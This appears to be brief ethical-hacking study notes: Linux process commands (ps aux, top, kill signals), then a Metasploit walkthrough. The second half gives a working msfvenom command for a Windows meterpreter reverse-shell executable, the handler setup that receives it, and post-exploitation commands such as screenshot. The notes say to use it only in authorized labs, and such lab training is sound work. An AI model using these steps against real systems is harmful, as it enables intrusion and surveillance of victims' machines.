**Linux Monitoring & Metasploit Ethical Hacking**

**1.ps aux Command**

ps aux displays all running processes with detailed information.

ps → Process Status

a → all users

u → user format

x → background processes

**Useful Commands**

ps aux | grep firefox

top: to check realtime processors

**Kill signals**

kill -9 PID

kill -19 to pause pid

kill -18 to resume pid

**2. Metasploit Exploitation** 

Use only in authorized lab environments.

Step 1: Create Payload

msfvenom -p windows/meterpreter/reverse_tcp LHOST=<Your_IP> -f exe -o shell.exe

Step 2: Start Listener (Handler)

msfconsole

use exploit/multi/handler

set payload windows/meterpreter/reverse_tcp

set LHOST <Your_IP>

run

**Meterpreter Commands**

sysinfo

getuid

ls

cd

screenshot